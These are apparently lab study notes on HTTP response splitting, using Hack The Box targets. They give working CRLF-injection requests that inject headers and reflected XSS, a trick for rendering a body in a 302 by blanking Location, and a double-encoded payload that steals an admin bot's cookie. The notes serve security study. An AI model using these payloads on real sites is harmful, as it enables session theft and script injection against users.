# HTTP Response Splitting

Input reflected into a response header (classically a redirect `Location` / `Refresh`) lets you inject headers, and with a double CRLF a whole body -> reflected XSS.

Identify (a standalone `Test: test` header appears):

```http
GET /?target=http%3A%2F%2Fhackthebox.com%0d%0aTest:%20test HTTP/1.1
```

Reflected XSS - two CRLFs end the headers and start a body; add `Content-Type: text/html` if the response isn't rendered:

```http
GET /?target=academy.hackthebox.com%0d%0aContent-Type:+text/html%0d%0a%0d%0a<html><script>alert(1)</script></html> HTTP/1.1
```

A `302` won't render a body unless you **blank the `Location`** (empty Location is invalid, so the browser shows the body - Chromium only, not Firefox):

```http
GET /?target=%0d%0aContent-Type:+text/html%0d%0a%0d%0a<html><script>alert(1)</script></html> HTTP/1.1
```

## Cookie theft via the admin bot

Payload the admin runs: `<script>document.location='/?admin='+document.cookie;</script>`. It crosses two hops, so **double-encode** (`%0d%0a`->`%250d%250a`, space->`%2520`, `=`->`%253D`, `+`->`%252B`):

```
target=%250d%250aContent-Type:%2520text/html%250d%250a%250d%250a<html><script>document.location%253D'/?admin='%252Bdocument.cookie;</script></html>
```

Then read the stolen cookie from the app log (`/log`). Also enables defacement, cache poisoning, and CSP/clickjacking-header bypass.
